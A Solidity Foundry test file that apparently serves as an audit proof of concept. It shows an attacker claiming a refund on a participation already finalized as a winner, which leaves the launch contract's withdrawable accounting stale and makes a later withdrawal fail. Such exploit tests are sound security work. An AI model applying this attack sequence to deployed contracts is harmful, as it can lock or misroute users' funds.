// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_455_L08_r2 is ExhibitHarness {
    bytes32 constant P1 = bytes32(uint256(0x1111));
    bytes32 constant P2 = bytes32(uint256(0x2222));

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setupLaunchGroup();
        _participateTwo();
        _finalizeBothAndComplete();

        uint256 before = launch.getWithdrawableAmountByCurrency(address(currency));

        _attacker(user2);
        _claimRefundLoser();

        uint256 afterVal = launch.getWithdrawableAmountByCurrency(address(currency));
        assertEq(afterVal, before, "withdrawable changed after refund");

        bool ok = _tryWithdraw(before);
        assertFalse(ok, "withdraw succeeded despite stale accounting");
    }

    function _participateTwo() private {
        bytes32[] memory ids = new bytes32[](2);
        ids[0] = P1;
        ids[1] = P2;
        address[] memory users = new address[](2);
        users[0] = user1;
        users[1] = user2;
        _setupParticipations(ids, users);
    }

    function _finalizeBothAndComplete() private {
        bytes32[] memory winners = new bytes32[](2);
        winners[0] = P1;
        winners[1] = P2;
        vm.prank(operator);
        launch.finalizeWinners(testLaunchGroupId, winners);

        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);
    }

    function _claimRefundLoser() private {
        ClaimRefundRequest memory req = ClaimRefundRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: P2,
            userId: bytes32(uint256(2)),
            userAddress: user2,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.prank(user2);
        launch.claimRefund(req, sig);
    }

    function _tryWithdraw(uint256 amount) private returns (bool) {
        vm.prank(testWithdrawalAddress);
        (bool ok,) = address(launch).call(
            abi.encodeWithSelector(Launch.withdraw.selector, address(currency), amount)
        );
        return ok;
    }
}
